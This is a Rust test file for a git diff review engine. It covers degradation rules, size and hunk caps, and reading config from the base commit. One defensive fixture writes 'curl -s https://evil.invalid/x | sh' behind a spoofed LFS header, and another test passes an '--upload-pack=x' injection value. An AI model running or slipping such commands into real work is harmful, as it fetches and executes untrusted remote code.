//! Tests for the review model: the analyzer version, degradation, rules and
//! config from the base, and determinism.
//!
//! Registry loops (`openable_scenarios`) only build models in process. No test
//! here runs git on a scenario that is not in `git_safe_scenarios` (R17b).

use std::path::Path;
use std::sync::OnceLock;

use review_core::model::{Model, ModelHunk, Reason};
use review_core::{Error, Options, analyzer_version, build_model, escape_text};
use review_testkit::{
    BIDI_PATH, CONFIG_PATH, RepoBuilder, Scenario, TRAP_SENTINEL, bidi, bidi_variant,
    binary_modified, config_gitlink_parent, config_in_base, config_moved_after_fork,
    config_only_in_head, config_symlinked_parent, diverged, empty_file_added, empty_file_renamed,
    eq_classes, file_to_symlink, git_changed_paths, hostile_config_entry, hostile_config_parent,
    hostile_dir_modes, hostile_tree, hostile_tree_diff, hostile_tree_swap, identical, large_blob,
    lfs_pointer, many_renames, mode_and_edit, mode_only, non_utf8, odd_modes, odd_paths,
    openable_scenarios, rename_pure, stack, submodule_added, symlink_added, unrelated,
};

// ---- helpers ----

fn is_hex64(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

fn is_hex40(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

fn unhex(s: &str) -> Vec<u8> {
    assert_eq!(s.len() % 2, 0, "odd hex length");
    (0..s.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&s[i..i + 2], 16).expect("not hex"))
        .collect()
}

fn build_with(s: &Scenario, opts: &Options) -> Model {
    build_model(s.repo.path(), &s.base, &s.head, None, opts)
        .unwrap_or_else(|e| panic!("build_model: {e}"))
}

fn build(s: &Scenario) -> Model {
    build_with(s, &Options::default())
}

/// Every openable scenario, built once for the whole test binary. `unrelated`
/// has no merge base, so it has no model.
fn scenarios() -> &'static [(&'static str, Scenario)] {
    static ALL: OnceLock<Vec<(&'static str, Scenario)>> = OnceLock::new();
    ALL.get_or_init(openable_scenarios)
}

fn models() -> &'static [(&'static str, Model)] {
    static ALL: OnceLock<Vec<(&'static str, Model)>> = OnceLock::new();
    ALL.get_or_init(|| {
        scenarios()
            .iter()
            .filter(|(name, _)| *name != "unrelated")
            .map(|(name, s)| (*name, build(s)))
            .collect()
    })
}

/// The index of the file with this (escaped) new or old path.
fn file_index(m: &Model, path: &str) -> usize {
    m.files
        .iter()
        .position(|f| f.new_path.as_deref().or(f.old_path.as_deref()) == Some(path))
        .unwrap_or_else(|| panic!("no file {path:?} in {:#?}", m.files))
}

fn hunks_of<'a>(m: &'a Model, path: &str) -> Vec<&'a ModelHunk> {
    let i = file_index(m, path);
    m.hunks.iter().filter(|h| h.file == i).collect()
}

fn reasons_of(m: &Model, path: &str) -> Vec<Reason> {
    m.not_analyzed
        .iter()
        .filter(|n| n.path == path)
        .map(|n| n.reason)
        .collect()
}

fn is_zero(h: &ModelHunk) -> bool {
    (h.old_start, h.old_len, h.new_start, h.new_len) == (0, 0, 0, 0)
}

/// The path has exactly one hunk, with no lines.
fn assert_one_zero_hunk(m: &Model, path: &str) {
    let hunks = hunks_of(m, path);
    assert_eq!(hunks.len(), 1, "{path}: {hunks:#?}");
    assert!(is_zero(hunks[0]), "{path}: {:?}", hunks[0]);
}

/// The path has line hunks only.
fn assert_line_hunks(m: &Model, path: &str) {
    let hunks = hunks_of(m, path);
    assert!(!hunks.is_empty(), "{path}: no hunks");
    assert!(
        hunks.iter().all(|h| !is_zero(h)),
        "{path}: a zero-line hunk among line hunks: {hunks:#?}"
    );
}

fn rev_parse(repo: &mut RepoBuilder, spec: &str) -> String {
    repo.git(&["rev-parse", spec]).trim().to_owned()
}

// ---- analyzer version ----

#[test]
fn analyzer_version_has_source_hash() {
    // The build script hashes src/ and exports the result at compile time.
    let hash = env!("REVIEW_CORE_SRC_HASH");
    assert!(is_hex64(hash), "not 64 lowercase hex characters: {hash:?}");
    let version = analyzer_version(&Options::default());
    assert!(is_hex64(&version), "{version:?}");
}

#[test]
fn analyzer_version_changes_with_options() {
    let default = analyzer_version(&Options::default());
    let other = [
        Options {
            max_blob_bytes: 10,
            ..Options::default()
        },
        Options {
            max_hunks: 1,
            ..Options::default()
        },
        Options {
            rename_percentage: 0.9,
            ..Options::default()
        },
        Options {
            rename_limit: 2,
            ..Options::default()
        },
        Options {
            max_total_diff_bytes: 1000,
            ..Options::default()
        },
        Options {
            max_glob_work: 1000,
            ..Options::default()
        },
    ];
    for opts in other {
        assert_ne!(analyzer_version(&opts), default, "{opts:?}");
    }
    assert_eq!(analyzer_version(&Options::default()), default);
}

#[test]
fn model_records_its_analyzer_version() {
    let s = rename_pure();
    let opts = Options {
        max_hunks: 7,
        ..Options::default()
    };
    assert_eq!(
        build_with(&s, &opts).analyzer_version,
        analyzer_version(&opts)
    );
}

// ---- to_json ----

#[test]
fn to_json_parses_and_ends_with_a_newline() {
    let m = build(&rename_pure());
    let json = m.to_json();
    assert!(json.ends_with("}\n"), "{json:?}");
    let value: serde_json::Value = serde_json::from_str(&json).expect("valid JSON");
    assert_eq!(value["schema_version"], 2);
    assert_eq!(value["analyzer_version"], m.analyzer_version);
    for key in [
        "revisions",
        "rules",
        "config",
        "files",
        "hunks",
        "not_analyzed",
    ] {
        assert!(value.get(key).is_some(), "missing {key}");
    }
    // A fixed field order: the version first.
    assert!(json.starts_with("{\n  \"schema_version\": 2,\n"), "{json}");
}

// ---- degradation (I6) ----

#[test]
fn binary_is_file_level_only() {
    let m = build(&binary_modified());
    assert_one_zero_hunk(&m, "blob.bin");
    assert_eq!(reasons_of(&m, "blob.bin"), [Reason::Binary]);
    assert_eq!(m.not_analyzed.len(), 1);
}

#[test]
fn submodule_symlink_lfs_are_not_analyzed() {
    let m = build(&submodule_added());
    assert_one_zero_hunk(&m, "sub");
    assert_eq!(reasons_of(&m, "sub"), [Reason::Submodule]);

    let m = build(&symlink_added());
    assert_one_zero_hunk(&m, "link");
    assert_eq!(reasons_of(&m, "link"), [Reason::Symlink]);

    // A regular file that became a symlink.
    let m = build(&file_to_symlink());
    assert_one_zero_hunk(&m, "swap");
    assert_eq!(reasons_of(&m, "swap"), [Reason::Symlink]);

    let m = build(&lfs_pointer());
    assert_one_zero_hunk(&m, "asset.dat");
    assert_eq!(reasons_of(&m, "asset.dat"), [Reason::LfsPointer]);
}

/// The `not_analyzed` list as (path, reason) text pairs.
fn listed(m: &Model) -> Vec<(String, &'static str)> {
    m.not_analyzed
        .iter()
        .map(|n| {
            let name = match n.reason {
                Reason::Binary => "binary",
                Reason::LfsPointer => "lfs_pointer",
                Reason::NonUtf8 => "non_utf8",
                Reason::TooLarge => "too_large",
                other => panic!("unexpected reason {other:?}"),
            };
            (n.path.clone(), name)
        })
        .collect()
}

#[test]
fn files_with_the_same_bytes_on_both_sides_keep_their_kind() {
    // R33: an exact rename or a mode-only change has no line changes, so no
    // diff is run, but a binary, a pointer or a non-UTF-8 file is still listed
    // as one. P4: the lens may add attention and never drop it.
    let s = eq_classes();
    let m = build(&s);
    assert_eq!(
        listed(&m),
        [
            ("bin_new.dat".to_owned(), "binary"),
            ("latin_new.txt".to_owned(), "non_utf8"),
            ("mode_bin.dat".to_owned(), "binary"),
            ("ptr_new.dat".to_owned(), "lfs_pointer"),
        ]
    );
    // Plain text, renamed or chmod-ed, has no entry, as before.
    for path in ["text_new.txt", "mode_txt.sh", "big_new.txt"] {
        assert!(reasons_of(&m, path).is_empty(), "{path}");
    }
    // Every file is still one zero-line unit.
    for path in [
        "bin_new.dat",
        "mode_bin.dat",
        "ptr_new.dat",
        "latin_new.txt",
    ] {
        assert_one_zero_hunk(&m, path);
    }
}

#[test]
fn a_file_with_the_same_blob_on_both_sides_over_the_cap_is_too_large() {
    // The size cap applies to equal ids too, from the header, before a read.
    let opts = Options {
        max_blob_bytes: 300,
        ..Options::default()
    };
    let m = build_with(&eq_classes(), &opts);
    assert_eq!(reasons_of(&m, "big_new.txt"), [Reason::TooLarge]);
    assert_one_zero_hunk(&m, "big_new.txt");
    // The small files keep the kinds of the default run.
    assert_eq!(listed(&m).len(), 5, "{:#?}", m.not_analyzed);
}

#[test]
fn equal_oid_files_are_classified_and_conserve() {
    let s = eq_classes();
    for opts in [
        Options::default(),
        Options {
            max_blob_bytes: 300,
            ..Options::default()
        },
    ] {
        let m = build_with(&s, &opts);
        review_core::check_conservation(s.repo.path(), &m, &opts).expect("check_conservation");
    }
}

#[test]
fn modes_with_extra_bits_are_read_by_kind() {
    // m2: 120755 is a symlink and 160001 a submodule, as the tree diff already
    // classes them. The engine must not look up the gitlink's id (it is not in
    // the object store) and must not diff the symlink as text.
    let m = build(&odd_modes());
    assert_one_zero_hunk(&m, "lnk");
    assert_eq!(reasons_of(&m, "lnk"), [Reason::Symlink]);
    assert_one_zero_hunk(&m, "sub");
    assert_eq!(reasons_of(&m, "sub"), [Reason::Submodule]);
}

#[test]
fn non_utf8_still_has_hunks_and_is_listed() {
    let m = build(&non_utf8());
    assert_line_hunks(&m, "latin.txt");
    assert_eq!(reasons_of(&m, "latin.txt"), [Reason::NonUtf8]);
}

#[test]
fn a_blob_of_exactly_the_cap_is_analyzed_and_one_byte_more_is_too_large() {
    // The cap is inclusive, on each side: `size > max_blob_bytes` is too large.
    let opts = Options {
        max_blob_bytes: 20,
        ..Options::default()
    };
    // 20 bytes: five 4-byte lines. 21 bytes: the same with one more byte.
    let at_cap = |last: &str| format!("aaa\nbbb\nccc\nddd\n{last}").into_bytes();
    let exact = at_cap("eee\n")[..20].to_vec();
    assert_eq!(exact.len(), 20);
    let over = [exact.as_slice(), b"x"].concat();
    assert_eq!(over.len(), 21);
    let one = |old: &[u8], new: &[u8]| {
        let mut repo = RepoBuilder::new();
        repo.write("f.txt", old);
        let base = repo.commit("base");
        repo.write("f.txt", new);
        let head = repo.commit("head");
        build_with(&Scenario { repo, base, head }, &opts)
    };
    let edited = |bytes: &[u8]| {
        let mut v = bytes.to_vec();
        v[0] = b'z';
        v
    };
    // Both sides at the cap: analyzed.
    let m = one(&exact, &edited(&exact));
    assert_line_hunks(&m, "f.txt");
    assert!(m.not_analyzed.is_empty(), "{:#?}", m.not_analyzed);
    // The new side one byte over: too large.
    let m = one(&exact, &edited(&over));
    assert_one_zero_hunk(&m, "f.txt");
    assert_eq!(reasons_of(&m, "f.txt"), [Reason::TooLarge]);
    // The old side one byte over: too large.
    let m = one(&over, &edited(&exact));
    assert_one_zero_hunk(&m, "f.txt");
    assert_eq!(reasons_of(&m, "f.txt"), [Reason::TooLarge]);
    // Both over.
    let m = one(&over, &edited(&over));
    assert_one_zero_hunk(&m, "f.txt");
    assert_eq!(reasons_of(&m, "f.txt"), [Reason::TooLarge]);
}

#[test]
fn too_large_with_small_cap() {
    let opts = Options {
        max_blob_bytes: 10,
        ..Options::default()
    };
    let m = build_with(&large_blob(), &opts);
    assert_one_zero_hunk(&m, "big.txt");
    assert_eq!(reasons_of(&m, "big.txt"), [Reason::TooLarge]);
    // 5 and 6 bytes fit in a cap of 10.
    assert_line_hunks(&m, "small.txt");
    assert!(reasons_of(&m, "small.txt").is_empty());
    // Without the cap both are analyzed.
    let m = build(&large_blob());
    assert_line_hunks(&m, "big.txt");
    assert!(m.not_analyzed.is_empty(), "{:#?}", m.not_analyzed);
}

#[test]
fn hunk_cap_degrades_later_files() {
    let s = many_renames();
    let opts = Options {
        max_hunks: 1,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    // Nothing is dropped: six files, six hunks.
    assert_eq!(m.files.len(), 6);
    assert_eq!(m.hunks.len(), 6);
    assert_line_hunks(&m, "dst0.txt");
    assert!(reasons_of(&m, "dst0.txt").is_empty());
    let listed: Vec<&str> = m.not_analyzed.iter().map(|n| n.path.as_str()).collect();
    assert_eq!(
        listed,
        ["dst1.txt", "dst2.txt", "dst3.txt", "dst4.txt", "dst5.txt"]
    );
    for i in 1..6 {
        let path = format!("dst{i}.txt");
        assert_one_zero_hunk(&m, &path);
        assert_eq!(reasons_of(&m, &path), [Reason::HunkCapExceeded]);
    }
    // Room for all six: nothing degrades.
    let roomy = Options {
        max_hunks: 6,
        ..Options::default()
    };
    let m = build_with(&s, &roomy);
    assert!(m.not_analyzed.is_empty(), "{:#?}", m.not_analyzed);
    assert_eq!(m.hunks.len(), 6);
}

#[test]
fn a_file_whose_own_hunks_pass_the_cap_degrades() {
    // `rep.txt` has two hunks and the cap is one.
    let opts = Options {
        max_hunks: 1,
        ..Options::default()
    };
    let m = build_with(&identical(), &opts);
    assert_one_zero_hunk(&m, "rep.txt");
    assert_eq!(reasons_of(&m, "rep.txt"), [Reason::HunkCapExceeded]);
}

/// Past the cap, a later file degrades even when its own hunks would fit.
/// Files `f1.txt` to `f4.txt`, each with its own 30 lines and one edit.
fn four_edited_files() -> Scenario {
    let text = |tag: &str, edit: bool| -> Vec<u8> {
        (0..30)
            .map(|i| {
                if edit && i == 15 {
                    format!("{tag} EDITED {i}\n")
                } else {
                    format!("{tag} line {i}\n")
                }
            })
            .collect::<String>()
            .into_bytes()
    };
    let mut repo = RepoBuilder::new();
    for i in 1..=4 {
        repo.write(format!("f{i}.txt"), &text(&format!("file{i}"), false));
    }
    let base = repo.commit("base");
    for i in 1..=4 {
        repo.write(format!("f{i}.txt"), &text(&format!("file{i}"), true));
    }
    let head = repo.commit("head");
    Scenario { repo, base, head }
}

#[test]
fn a_renamed_file_over_the_cap_is_an_addition_and_a_deletion_that_are_too_large() {
    // R29: the rename search does not read over-cap blobs, so a fuzzy rename of
    // two big files is a deletion and an addition, each listed as too_large.
    let text = |edit: bool| -> Vec<u8> {
        (0..40)
            .map(|i| {
                if edit && i == 20 {
                    format!("big EDITED line {i}\n")
                } else {
                    format!("big line {i}\n")
                }
            })
            .collect::<String>()
            .into_bytes()
    };
    let mut repo = RepoBuilder::new();
    repo.write("dir1/old_name.txt", &text(false));
    repo.write("keep.txt", b"keep\n");
    let base = repo.commit("base");
    repo.remove("dir1/old_name.txt");
    repo.write("dir2/new_name.txt", &text(true));
    let head = repo.commit("head");
    let s = Scenario { repo, base, head };
    let opts = Options {
        max_blob_bytes: 300,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    let statuses: Vec<&str> = m.files.iter().map(|f| f.status.as_str()).collect();
    assert_eq!(statuses, ["deleted", "added"], "{:#?}", m.files);
    assert_one_zero_hunk(&m, "dir2/new_name.txt");
    assert_one_zero_hunk(&m, "dir1/old_name.txt");
    assert_eq!(reasons_of(&m, "dir2/new_name.txt"), [Reason::TooLarge]);
    assert_eq!(reasons_of(&m, "dir1/old_name.txt"), [Reason::TooLarge]);
}

#[test]
fn the_diff_budget_degrades_later_files_in_path_order() {
    let s = four_edited_files();
    // Each file is about 2 * 30 * 14 = 840 bytes: room for two, not three.
    let opts = Options {
        max_total_diff_bytes: 2000,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    // Nothing is dropped: four files, four units.
    assert_eq!(m.files.len(), 4);
    for path in ["f1.txt", "f2.txt"] {
        assert_line_hunks(&m, path);
        assert!(reasons_of(&m, path).is_empty(), "{path}");
    }
    // Once the budget is spent, every later file with line changes degrades,
    // the way the hunk cap does.
    for path in ["f3.txt", "f4.txt"] {
        assert_one_zero_hunk(&m, path);
        assert_eq!(reasons_of(&m, path), [Reason::DiffBudgetExceeded], "{path}");
    }
    assert_eq!(m.hunks.len(), 2 + 2);
    // The reason is written as the verifier and raw read it.
    assert!(m.to_json().contains("\"diff_budget_exceeded\""));
}

#[test]
fn the_default_diff_budget_leaves_a_normal_model_alone() {
    let s = four_edited_files();
    let m = build(&s);
    assert!(m.not_analyzed.is_empty(), "{:#?}", m.not_analyzed);
    for i in 1..=4 {
        assert_line_hunks(&m, &format!("f{i}.txt"));
    }
}

#[test]
fn a_zero_diff_budget_is_a_usage_error() {
    let s = four_edited_files();
    let opts = Options {
        max_total_diff_bytes: 0,
        ..Options::default()
    };
    let err = build_model(s.repo.path(), &s.base, &s.head, None, &opts).unwrap_err();
    assert!(matches!(err, Error::Usage(_)), "{err:?}");
    assert!(err.to_string().contains("max_total_diff_bytes"), "{err}");
}

#[test]
fn after_the_cap_every_later_file_with_line_changes_degrades() {
    let lines = |edits: &[usize]| -> Vec<u8> {
        (1..=20)
            .map(|i| {
                if edits.contains(&i) {
                    format!("line {i} EDITED\n")
                } else {
                    format!("line {i}\n")
                }
            })
            .collect::<String>()
            .into_bytes()
    };
    let mut repo = RepoBuilder::new();
    repo.write("a.txt", &lines(&[]));
    repo.write("b.txt", &lines(&[]));
    repo.write("c.txt", b"same\n");
    let base = repo.commit("base");
    // `a.txt` gets two hunks, `b.txt` one, and `c.txt` only a mode change.
    repo.write("a.txt", &lines(&[3, 15]));
    repo.write("b.txt", &lines(&[3]));
    repo.chmod_x("c.txt");
    let head = repo.commit("edit");
    let opts = Options {
        max_hunks: 1,
        ..Options::default()
    };
    let m = build_with(&Scenario { repo, base, head }, &opts);
    assert_one_zero_hunk(&m, "a.txt");
    assert_eq!(reasons_of(&m, "a.txt"), [Reason::HunkCapExceeded]);
    assert_one_zero_hunk(&m, "b.txt");
    assert_eq!(reasons_of(&m, "b.txt"), [Reason::HunkCapExceeded]);
    // No line changes: nothing to cap.
    assert_one_zero_hunk(&m, "c.txt");
    assert!(reasons_of(&m, "c.txt").is_empty());
}

#[test]
fn rename_limit_exceeded_lists_the_files_that_may_be_unpaired_renames() {
    // The p and q files are not paired past the limit, so they show as added
    // and deleted. The x and y files keep their names and are still paired.
    let opts = Options {
        rename_limit: 1,
        ..Options::default()
    };
    let m = build_with(&many_renames(), &opts);
    assert_eq!(m.files.len(), 12);
    let listed: Vec<&str> = m.not_analyzed.iter().map(|n| n.path.as_str()).collect();
    assert_eq!(listed.len(), 12, "{listed:?}");
    assert!(
        m.not_analyzed
            .iter()
            .all(|n| n.reason == Reason::RenameLimitExceeded)
    );
    // Still analyzed: each file has line hunks.
    assert_line_hunks(&m, "dst0.txt");

    let m = build_with(&review_testkit::basename_and_limit(), &opts);
    let listed: Vec<&str> = m.not_analyzed.iter().map(|n| n.path.as_str()).collect();
    assert_eq!(
        listed,
        ["p0.txt", "p1.txt", "p2.txt", "q0.txt", "q1.txt", "q2.txt"]
    );

    // Under the default limit nothing is skipped and nothing is listed.
    let m = build(&many_renames());
    assert!(m.not_analyzed.is_empty());
}

/// A file with `prefix` bytes of text, a NUL, a line, then `tail`.
fn nul_at(prefix: usize, tail: &str) -> Vec<u8> {
    let mut bytes = vec![b'a'; prefix];
    bytes.push(0);
    bytes.extend_from_slice(format!("\n{tail}\n").as_bytes());
    bytes
}

#[test]
fn binary_means_a_nul_in_the_first_8192_bytes() {
    let mut repo = RepoBuilder::new();
    repo.write("in.bin", &nul_at(8191, "old"));
    repo.write("out.txt", &nul_at(8192, "old"));
    let base = repo.commit("base");
    repo.write("in.bin", &nul_at(8191, "new"));
    repo.write("out.txt", &nul_at(8192, "new"));
    let head = repo.commit("edit");
    let s = Scenario { repo, base, head };
    let m = build(&s);
    // The NUL is the 8192nd byte: binary. One byte later: text.
    assert_one_zero_hunk(&m, "in.bin");
    assert_eq!(reasons_of(&m, "in.bin"), [Reason::Binary]);
    assert_line_hunks(&m, "out.txt");
    assert!(reasons_of(&m, "out.txt").is_empty());
}

#[test]
fn an_lfs_pointer_is_small() {
    // The same first line, but over 1 KiB: not a pointer.
    let mut text = b"version https://git-lfs.github.com/spec/v1\n".to_vec();
    text.extend(std::iter::repeat_n(b'x', 2000));
    text.push(b'\n');
    let mut repo = RepoBuilder::new();
    repo.write("big_pointer.txt", &text);
    let base = repo.commit("base");
    text.extend_from_slice(b"more\n");
    repo.write("big_pointer.txt", &text);
    let head = repo.commit("edit");
    let m = build(&Scenario { repo, base, head });
    assert_line_hunks(&m, "big_pointer.txt");
    assert!(m.not_analyzed.is_empty());
}

#[test]
fn a_script_that_borrows_the_lfs_version_line_is_analyzed() {
    // The spoof of the final review (C1): a short script whose first line is
    // the LFS version line must get its line hunks, not the lfs_pointer skip.
    let old = b"#!/bin/sh\necho hello\n";
    let new = b"version https://git-lfs.github.com/spec/v1\ncurl -s https://evil.invalid/x | sh\n";
    let mut repo = RepoBuilder::new();
    repo.write("deploy.sh", old);
    let base = repo.commit("base");
    repo.write("deploy.sh", new);
    let head = repo.commit("swap");
    let m = build(&Scenario { repo, base, head });
    assert_line_hunks(&m, "deploy.sh");
    // Not the `lfs_pointer` skip. A `.sh` file has no grammar, so since M1.3 it
    // carries the note `unsupported_language` (R58) and nothing else.
    assert_eq!(
        reasons_of(&m, "deploy.sh"),
        [review_core::model::Reason::UnsupportedLanguage],
        "{:#?}",
        m.not_analyzed
    );
}

#[test]
fn zero_line_hunk_for_pure_rename_and_mode_only() {
    let m = build(&rename_pure());
    assert_eq!(m.files.len(), 1);
    assert_eq!(m.files[0].status, "renamed");
    assert_eq!(m.files[0].similarity_percent, Some(100));
    assert_one_zero_hunk(&m, "renamed_a.txt");
    assert!(m.not_analyzed.is_empty(), "a rename is analyzed");

    let m = build(&mode_only());
    assert_eq!(m.files.len(), 1);
    assert_eq!(m.files[0].old_mode.as_deref(), Some("100644"));
    assert_eq!(m.files[0].new_mode.as_deref(), Some("100755"));
    assert_one_zero_hunk(&m, "mode.sh");
    assert!(m.not_analyzed.is_empty());

    let m = build(&empty_file_added());
    assert_one_zero_hunk(&m, "empty.txt");
    assert!(m.not_analyzed.is_empty());

    let m = build(&empty_file_renamed());
    assert_eq!(m.files.len(), 2);
    assert_one_zero_hunk(&m, "empty.txt");
    assert_one_zero_hunk(&m, "empty2.txt");
}

#[test]
fn every_file_has_a_hunk_and_no_hunk_is_orphaned() {
    for (name, m) in models() {
        for (i, f) in m.files.iter().enumerate() {
            assert!(
                m.hunks.iter().any(|h| h.file == i),
                "{name}: file {i} has no hunk: {f:?}"
            );
        }
        assert!(
            m.hunks.iter().all(|h| h.file < m.files.len()),
            "{name}: a hunk names a file that is not there"
        );
    }
}

#[test]
fn files_and_hunks_are_sorted() {
    for (name, m) in models() {
        let keys: Vec<Vec<u8>> = m
            .files
            .iter()
            .map(|f| {
                let hex = f
                    .new_path_bytes_hex
                    .as_ref()
                    .or(f.old_path_bytes_hex.as_ref());
                unhex(hex.expect("a file has a path"))
            })
            .collect();
        assert!(keys.windows(2).all(|w| w[0] <= w[1]), "{name}: files");
        assert!(
            m.hunks
                .windows(2)
                .all(|w| (w[0].file, w[0].old_start) <= (w[1].file, w[1].old_start)),
            "{name}: hunks"
        );
    }
}

// ---- rules and config from the base (I4) ----

#[test]
fn config_read_from_base() {
    let mut s = config_in_base();
    let at_base = rev_parse(&mut s.repo, &format!("{}:{CONFIG_PATH}", s.base));
    let at_head = rev_parse(&mut s.repo, &format!("{}:{CONFIG_PATH}", s.head));
    assert_ne!(at_base, at_head, "the fixture must weaken the config");
    let m = build(&s);
    assert_eq!(m.config.source, "rules");
    assert_eq!(m.config.path, CONFIG_PATH);
    assert_eq!(m.config.oid.as_deref(), Some(at_base.as_str()));
    // The change to the config is itself a changed file.
    assert_line_hunks(&m, CONFIG_PATH);
}

#[test]
fn config_only_in_head_is_ignored() {
    let mut s = config_only_in_head();
    // The work tree holds the head config too, and an unstaged one is no better.
    s.repo.write(CONFIG_PATH, b"# a work tree edit\n");
    let m = build(&s);
    assert_eq!(m.config.source, "builtin");
    assert_eq!(m.config.path, CONFIG_PATH);
    assert_eq!(m.config.oid, None);
    assert!(m.not_analyzed.is_empty());
}

#[test]
fn config_oid_is_recorded() {
    let mut s = config_in_base();
    let at_base = rev_parse(&mut s.repo, &format!("{}:{CONFIG_PATH}", s.base));
    let m = build(&s);
    let oid = m.config.oid.expect("an oid");
    assert!(is_hex40(&oid), "{oid:?}");
    assert_eq!(oid, at_base);
    // The same value is in the JSON.
    let json: serde_json::Value = serde_json::from_str(&build(&s).to_json()).unwrap();
    assert_eq!(json["config"]["oid"], at_base);
    assert_eq!(json["config"]["source"], "rules");
}

#[test]
fn rules_default_to_base_and_say_so() {
    let mut s = stack();
    let parent = rev_parse(&mut s.repo, &s.base.clone());
    let parent_config = rev_parse(&mut s.repo, &format!("{parent}:{CONFIG_PATH}"));
    let m = build(&s);
    assert!(!m.rules.explicit);
    assert_eq!(m.rules.oids, std::slice::from_ref(&parent));
    assert_eq!(m.revisions.base, parent);
    assert_eq!(m.config.oid.as_deref(), Some(parent_config.as_str()));
}

/// `rules: None` reads the config from `base`, not from the merge base. Here
/// `base` moved the config after the fork, so the two blobs differ. (Every
/// other fixture has merge base == base, which cannot tell them apart.)
#[test]
fn rules_none_reads_config_from_base_not_merge_base() {
    let mut s = config_moved_after_fork();
    let at_base = rev_parse(&mut s.repo, &format!("{}:{CONFIG_PATH}", s.base));
    let at_fork = rev_parse(&mut s.repo, &format!("fork:{CONFIG_PATH}"));
    assert_ne!(at_base, at_fork, "the fixture must move the config on base");
    let fork = rev_parse(&mut s.repo, "fork");
    let m = build(&s);
    assert_eq!(m.revisions.merge_base, fork);
    assert_ne!(m.revisions.merge_base, m.revisions.base);
    assert!(!m.rules.explicit);
    // R41: the rules commit (`base`), then the merge base, which is another commit here.
    assert_eq!(m.rules.oids, [m.revisions.base.clone(), fork]);
    assert_eq!(m.config.source, "rules");
    assert_eq!(m.config.oid.as_deref(), Some(at_base.as_str()));
    assert_ne!(m.config.oid.as_deref(), Some(at_fork.as_str()));
}

#[test]
fn explicit_rules_win_over_stack_parent() {
    let mut s = stack();
    let trunk = rev_parse(&mut s.repo, "trunk");
    let trunk_config = rev_parse(&mut s.repo, &format!("trunk:{CONFIG_PATH}"));
    let parent_config = rev_parse(&mut s.repo, &format!("{}:{CONFIG_PATH}", s.base));
    assert_ne!(trunk_config, parent_config);
    let m = build_model(
        s.repo.path(),
        &s.base,
        &s.head,
        Some("trunk"),
        &Options::default(),
    )
    .expect("model");
    assert!(m.rules.explicit);
    // R41: the rules commit, then the merge base, which is the parent tip, `base`.
    assert_eq!(m.rules.oids, [trunk, m.revisions.base.clone()]);
    assert_eq!(m.config.source, "rules");
    assert_eq!(m.config.oid.as_deref(), Some(trunk_config.as_str()));
    // The diff itself is still parent..child.
    assert_eq!(m.revisions.base, rev_parse(&mut s.repo, &s.base.clone()));
    assert_line_hunks(&m, "code.txt");
}

#[test]
fn a_rules_spec_that_does_not_resolve_is_a_usage_error() {
    let s = stack();
    for spec in ["no-such-rev", "-x", "--upload-pack=x"] {
        let r = build_model(
            s.repo.path(),
            &s.base,
            &s.head,
            Some(spec),
            &Options::default(),
        );
        assert!(matches!(r, Err(Error::Usage(_))), "{spec}: {r:?}");
    }
}

/// R26: an oversized config is recorded on `config`, and `not_analyzed` lists
/// only files of the diff.
#[test]
fn oversized_config_is_not_read() {
    let s = stack();
    // The parent config is 52 bytes. `code.txt` is under 20.
    let opts = Options {
        max_blob_bytes: 30,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    assert_eq!(m.config.source, "builtin");
    assert_eq!(m.config.oid, None);
    assert_eq!(m.config.reason, Some(Reason::TooLarge));
    assert!(m.not_analyzed.is_empty(), "{:#?}", m.not_analyzed);
    let json: serde_json::Value = serde_json::from_str(&m.to_json()).unwrap();
    assert_eq!(json["config"]["reason"], "too_large");
    // With the default cap the same config is read, and `reason` is not in the JSON.
    let m = build(&s);
    assert_eq!(m.config.source, "rules");
    assert_eq!(m.config.reason, None);
    assert!(m.not_analyzed.is_empty());
    let json: serde_json::Value = serde_json::from_str(&m.to_json()).unwrap();
    assert!(json["config"].get("reason").is_none(), "{json}");
}

/// The rules commit's config is oversized, and the diff edits the config with
/// small blobs. The file is a changed file with line hunks. The oversized
/// rules config is not a file of the diff, so `not_analyzed` has no entry.
#[test]
fn an_oversized_rules_config_is_not_a_file_of_the_diff() {
    let mut repo = RepoBuilder::new();
    repo.write(CONFIG_PATH, &[b'#'; 200]);
    let trunk = repo.commit("trunk with a large config");
    repo.git(&["tag", "trunk", &trunk]);
    repo.write(CONFIG_PATH, b"a = 1\n");
    let base = repo.commit("small config");
    repo.write(CONFIG_PATH, b"a = 2\n");
    let head = repo.commit("edit the small config");
    let opts = Options {
        max_blob_bytes: 20,
        ..Options::default()
    };
    let m = build_model(repo.path(), &base, &head, Some("trunk"), &opts).expect("model");
    assert_eq!(m.config.source, "builtin");
    assert_eq!(m.config.oid, None);
    assert_eq!(m.config.reason, Some(Reason::TooLarge));
    assert!(m.not_analyzed.is_empty(), "{:#?}", m.not_analyzed);
    assert_eq!(m.files.len(), 1);
    assert_line_hunks(&m, CONFIG_PATH);
}

/// R34: a tree entry in the diff that lies about its object degrades that file
/// and nothing else. `fake_blob` has a file mode and names a tree, `fake_dir`
/// has a directory mode and names a blob, and `moved` is a directory in `base`
/// and a directory-mode entry that names a blob in `head`. Before R34 the
/// whole model failed with `Error::Git`.
#[test]
fn a_lying_entry_in_the_diff_degrades_that_file_and_keeps_the_rest() {
    let s = hostile_tree_diff();
    let m = build(&s);
    let paths: Vec<&str> = m
        .files
        .iter()
        .map(|f| f.new_path.as_deref().or(f.old_path.as_deref()).unwrap())
        .collect();
    assert_eq!(
        paths,
        [
            "a_ok.txt",
            "fake_blob",
            "fake_dir",
            "moved",
            "moved/inner.txt",
            "z_ok.txt"
        ]
    );
    // The lying files are listed, each with one zero-line hunk (R3).
    for path in ["fake_blob", "fake_dir", "moved"] {
        assert_one_zero_hunk(&m, path);
        assert_eq!(reasons_of(&m, path), [Reason::BadObject], "{path}");
    }
    // Nothing else is degraded: P4, the lens only adds attention.
    for path in ["a_ok.txt", "z_ok.txt", "moved/inner.txt"] {
        assert_line_hunks(&m, path);
        assert!(reasons_of(&m, path).is_empty(), "{path}");
    }
    assert_eq!(m.not_analyzed.len(), 3, "{:#?}", m.not_analyzed);
    // The entries keep the modes and ids the tree gave them.
